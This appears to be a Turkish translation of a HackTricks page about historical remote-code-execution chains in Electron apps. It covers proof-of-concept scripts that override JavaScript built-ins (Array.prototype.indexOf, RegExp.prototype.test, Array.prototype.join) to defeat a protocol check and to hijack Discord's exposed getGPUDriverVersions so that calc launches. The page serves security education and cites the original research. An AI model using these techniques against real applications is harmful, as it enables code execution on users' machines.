# <span class="translation-source-anchor" id="electron-contextisolation-rce-via-preload-code"></span>Electron contextIsolation: preload kodu aracılığıyla RCE

{{#include ../../banners/hacktricks-training.md}}

Bunlar, preload kodunun JavaScript yerleşiklerini veya ayrıcalıklı API'leri saldırganın kontrolündeki renderer içeriğiyle paylaştığı **tarihî saldırı zincirleridir** . Context isolation etkin olduğunda preload ve sayfa normalde ayrı JavaScript realm'lerinde çalışır; bu nedenle sayfadaki prototip geçersiz kılmaları preload nesnelerini otomatik olarak etkilemez. Saldırı zincirini tam Electron/uygulama sürümüne ve köprü uygulamasına göre doğrulayın.<sup>[[3]](#references)</sup>

## <span class="translation-source-anchor" id="example-1"></span>Örnek 1

[https://speakerdeck.com/masatokinugawa/electron-abusing-the-lack-of-context-isolation-curecon-en?slide=30](https://speakerdeck.com/masatokinugawa/electron-abusing-the-lack-of-context-isolation-curecon-en?slide=30)<sup>[[1]](#references)</sup> kaynağından örnek

Bu kod, http(s) bağlantılarını varsayılan tarayıcıda açar:

![Electron contextIsolation: preload kodu aracılığıyla RCE - Örnek 1: Bu kod, http(s) bağlantılarını varsayılan tarayıcıda açar](<../../images/image (768).png>)

Etkilenen tarihî uygulamada, `file:///C:/Windows/System32/calc.exe` gibi yerel dosya gezinmeleri işletim sistemini başlatan bir yola ulaşabiliyordu; `SAFE_PROTOCOLS.indexOf` bunu engellemek üzere tasarlanmıştı.

Dolayısıyla saldırgan, bu JS kodunu XSS veya rastgele sayfa gezinmesi yoluyla enjekte edebilirdi:

```html
<script>
  Array.prototype.indexOf = function () {
    return 1337
  }
</script>
```

`SAFE_PROTOCOLS.indexOf` çağrısı her zaman 1337 döndüreceğinden, saldırgan korumayı aşarak calc'i çalıştırabilir. Son istismar:

```html
<script>
  Array.prototype.indexOf = function () {
    return 1337
  }
</script>
<a href="file:///C:/Windows/systemd32/calc.exe">CLICK</a>
```

İzin isteyen bir istem olmadan programları çalıştırmanın diğer yolları için özgün slaytlara bakın.<sup>[[1]](#references)</sup>

Tarihî Discord saldırı zincirinde, UNC biçimindeki `file://127.0.0.1/electron/rce.jar` dosyasının yüklenmesi de olası bir başka çalıştırma yolu olarak ele alınmıştı; erişilebilirliği tam Windows/Electron derlemesinde doğrulayın.<sup>[[2]](#references)</sup>

## <span class="translation-source-anchor" id="example-2-discord-app-rce"></span>Örnek 2: Discord uygulamasında RCE

[https://mksben.l0.cm/2020/10/discord-desktop-rce.html?m=1](https://mksben.l0.cm/2020/10/discord-desktop-rce.html?m=1)<sup>[[2]](#references)</sup> kaynağından örnek

Preload betiklerini incelerken Discord'un, izin verilen bazı modüllerin `DiscordNative.nativeModules.requireModule('MODULE-NAME')` aracılığıyla çağrılmasını sağlayan işlevi web sayfasına açığa çıkardığını buldum.\
Burada, _child_process_ modülü gibi doğrudan RCE için kullanılabilecek modülleri kullanamadım; ancak **JavaScript'in yerleşik yöntemlerini geçersiz kılarak RCE elde edilebilen ve açığa çıkarılan modülün çalışmasına müdahale eden bir kod buldum** .

Aşağıdaki PoC'dir. devTools'tan "_discord_utils_" adlı modülde tanımlı **`getGPUDriverVersions` işlevini çağırdığımda** **calc** uygulamasının **açıldığını** doğrulayabildim; **`RegExp.prototype.test` ve `Array.prototype.join` yöntemlerini geçersiz kılarken**.

```javascript
RegExp.prototype.test = function () {
  return false
}
Array.prototype.join = function () {
  return "calc"
}
DiscordNative.nativeModules
  .requireModule("discord_utils")
  .getGPUDriverVersions()
```

`getGPUDriverVersions` işlevi, aşağıdaki gibi "_execa_" kitaplığını kullanarak programı çalıştırmaya çalışır:

```javascript
module.exports.getGPUDriverVersions = async () => {
  if (process.platform !== "win32") {
    return {}
  }

  const result = {}
  const nvidiaSmiPath = `${process.env["ProgramW6432"]}/NVIDIA Corporation/NVSMI/nvidia-smi.exe`

  try {
    result.nvidia = parseNvidiaSmiOutput(await execa(nvidiaSmiPath, []))
  } catch (e) {
    result.nvidia = { error: e.toString() }
  }

  return result
}
```

Normalde _execa_ , `nvidiaSmiPath` değişkeninde belirtilen "_nvidia-smi.exe_" dosyasını çalıştırmaya çalışır; ancak `RegExp.prototype.test` ve `Array.prototype.join` geçersiz kılındığından, **argüman "**_**calc**_**" olarak _execa**_**'nın iç işleyişinde değiştirilir**.

Daha açık olarak, tarihî `cross-spawn` ayrıştırıcısındaki komut çözümleme ve argüman işleme yolları etkilenerek argüman değiştirilir.<sup>[[4]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>Kaynaklar

- [1] [Electron: Bağlam yalıtımının yokluğunu kötüye kullanma - CureCon (İngilizce)](https://speakerdeck.com/masatokinugawa/electron-abusing-the-lack-of-context-isolation-curecon-en?slide=30)
- [2] [Discord Masaüstü uygulamasında RCE](https://mksben.l0.cm/2020/10/discord-desktop-rce.html?m=1)
- [3] [Electron — Bağlam yalıtımı](https://www.electronjs.org/docs/latest/tutorial/context-isolation)
- [4] [Zincirde kullanılan `node-cross-spawn` ayrıştırıcı revizyonu ve tam yollar (36–55. satırlar)](https://github.com/moxystudio/node-cross-spawn/blob/16feb534e818668594fd530b113a028c0c06bddc/lib/parse.js#L36-L55)

{{#include ../../banners/hacktricks-training.md}}
